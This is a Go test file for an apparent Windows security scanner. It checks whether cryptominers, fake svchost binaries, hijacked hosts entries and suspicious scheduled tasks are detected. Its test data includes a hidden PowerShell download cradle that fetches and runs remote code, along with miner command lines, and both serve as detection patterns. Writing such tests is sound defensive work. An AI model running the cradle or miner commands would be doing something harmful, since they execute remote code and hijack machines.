package main

import "testing"

func lv(s Snapshot) map[string]string {
	m := map[string]string{}
	for _, f := range securityFindings(&s) {
		m[f.Title] = f.Level
	}
	return m
}
func worst(s Snapshot) string {
	f := securityFindings(&s)
	if len(f) == 0 {
		return ""
	}
	return f[0].Level
}

func TestProcesses(t *testing.T) {
	u := `C:\Users\o\AppData\Local\`
	pub := "51.15.1.1"
	cases := []struct {
		name string
		p    Proc
		c    []Conn
		want string
	}{
		{"xmrig", Proc{Name: "xmrig.exe", Path: u + `x\xmrig.exe`, Sig: "none"}, nil, "danger"},
		{"renamed miner", Proc{Name: "update.exe", Cmd: "update.exe -o stratum+ssl://a.b:443 -u x", Sig: "none"}, nil, "danger"},
		{"xmrig args", Proc{Name: "a.exe", Cmd: "a.exe --donate-level 1", Sig: "ok"}, nil, "danger"},
		{"fake svchost", Proc{Name: "svchost.exe", Path: u + `svchost.exe`, Sig: "none"}, nil, "danger"},
		{"nested fake", Proc{Name: "svchost.exe", Path: `C:\Windows\System32\x\svchost.exe`, Sig: "none"}, nil, "danger"},
		{"real svchost", Proc{Name: "svchost.exe", Path: `C:\Windows\System32\svchost.exe`, Sig: "ok"}, nil, ""},
		{"real explorer", Proc{Name: "explorer.exe", Path: `C:\WINDOWS\explorer.exe`, Sig: "ok", CPU: 40}, nil, ""},
		{"protected, path hidden", Proc{Name: "csrss.exe", Sig: "unknown"}, nil, ""},
		{"lookalike", Proc{Name: "svch0st.exe", Path: `C:\x\svch0st.exe`, Sig: "none"}, nil, "danger"},
		{"swapped", Proc{Name: "scvhost.exe", Path: `C:\x\scvhost.exe`, Sig: "none"}, nil, "danger"},
		{"pool port idle", Proc{Name: "z.exe", Path: `C:\z\z.exe`, Sig: "none"}, []Conn{{9, pub, 3333}}, "check"},
		{"pool port busy", Proc{Name: "z.exe", Path: `C:\z\z.exe`, Sig: "none", CPU: 60}, []Conn{{9, pub, 3333}}, "danger"},
		{"adb to tablet", Proc{Name: "adb.exe", Path: `C:\z\adb.exe`, Sig: "none"}, []Conn{{9, "192.168.1.5", 5555}}, ""},
		{"hollow notepad", Proc{Name: "notepad.exe", Path: `C:\Windows\System32\notepad.exe`, Sig: "ok", CPU: 50}, []Conn{{9, pub, 443}}, "check"},
		{"temp unsigned", Proc{Name: "q.exe", Path: u + `Temp\q.exe`, Sig: "none"}, nil, "check"},
		{"busy unsigned", Proc{Name: "q.exe", Path: `C:\g\q.exe`, Sig: "none", CPU: 50}, nil, "check"},
		{"gpu unsigned", Proc{Name: "q.exe", Path: `C:\g\q.exe`, Sig: "none", GPU: 80}, nil, "check"},
		{"edge busy", Proc{Name: "msedge.exe", Path: `C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`, Sig: "ok", CPU: 60}, []Conn{{9, pub, 443}}, ""},
		{"quiet unsigned dev tool", Proc{Name: "node_modules_bin.exe", Path: u + `Programs\n\n.exe`, Sig: "none"}, nil, ""},
		{"store whatsapp", Proc{Name: "WhatsApp.exe", Path: `C:\Program Files\WindowsApps\w\WhatsApp.exe`, Sig: "store", CPU: 30}, nil, ""},
		{"download cradle", Proc{Name: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, Sig: "ok", Cmd: `powershell -w hidden IEX (New-Object Net.WebClient).DownloadString('http://x')`}, nil, "danger"},
		{"plain powershell", Proc{Name: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, Sig: "ok", Cmd: `powershell -ExecutionPolicy Bypass -File C:\dev\build.ps1`}, nil, ""},
		{"self", Proc{Name: "xmrig.exe", Self: true}, nil, ""},
	}
	for _, c := range cases {
		c.p.PID = 9
		if got := worst(Snapshot{Procs: []Proc{c.p}, Conns: c.c}); got != c.want {
			t.Errorf("%s: got %q want %q", c.name, got, c.want)
		}
	}
}

func TestOther(t *testing.T) {
	if worst(Snapshot{DNS: []string{"xmr-eu1.nanopool.org"}}) != "check" || worst(Snapshot{DNS: []string{"notnanopool.org", "github.com"}}) != "" {
		t.Error("dns")
	}
	if worst(Snapshot{Hosts: []string{"0.0.0.0 update.microsoft.com"}}) != "danger" || worst(Snapshot{Hosts: []string{"127.0.0.1 kubernetes.docker.internal"}}) != "" {
		t.Error("hosts")
	}
	if worst(Snapshot{AV: 2}) != "danger" || worst(Snapshot{AV: -1, Firewall: -1}) != "" {
		t.Error("av")
	}
	miner := Startup{Name: "u", Enabled: true, Path: `C:\Users\o\AppData\Roaming\u.exe`, Sig: "none"}
	if worst(Snapshot{Tasks: []Startup{miner}}) != "check" {
		t.Error("task")
	}
	miner.Enabled = false
	if worst(Snapshot{Tasks: []Startup{miner}}) != "" {
		t.Error("disabled task")
	}
}

func TestSpeed(t *testing.T) {
	s := Snapshot{PowerMode: "balanced", DiskTotalGB: 237, DiskFreeGB: 111, MemPct: 62,
		Procs:    []Proc{{PID: 5, Name: "msedge.exe", MemMB: 1966}},
		Startups: []Startup{{Name: "MicrosoftEdgeAutoLaunch_1", Enabled: true}, {Name: "OneDrive", Path: `C:\Program Files\Microsoft OneDrive\OneDrive.exe`, Enabled: true}, {Name: "qBittorrent", Enabled: true}, {Name: "WhatsApp", Enabled: true}, {Name: "Teams", Enabled: false}}}
	f := speedFindings(&s)
	if len(f) != 3 || len(f[1].Evidence) != 3 {
		t.Errorf("%+v", f)
	}
}

func TestParse(t *testing.T) {
	x := `<Tasks><!-- \Evil\Up --><Task version="1.2"><RegistrationInfo><URI>\Evil\Up</URI></RegistrationInfo><Settings><Enabled>true</Enabled></Settings><Actions><Exec><Command>C:\Users\o\AppData\Roaming\u.exe</Command><Arguments>-a rx/0 &quot;q&quot;</Arguments></Exec></Actions></Task>
<!-- \Off --><Task version="1.2"><Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers><Settings><Enabled>false</Enabled></Settings><Actions><Exec><Command>"a.exe"</Command></Exec></Actions></Task></Tasks>`
	p := parseTasks(x)
	if len(p) != 2 || p[0].Name != "Up" || !p[0].Enabled || p[0].Command != `C:\Users\o\AppData\Roaming\u.exe -a rx/0 "q"` || p[1].Name != "Off" || p[1].Enabled {
		t.Errorf("%+v", p)
	}
	if h := hostLines("# x\n127.0.0.1 a b # c\n\n::1\n"); len(h) != 1 || h[0] != "127.0.0.1 a b" {
		t.Error(h)
	}
}
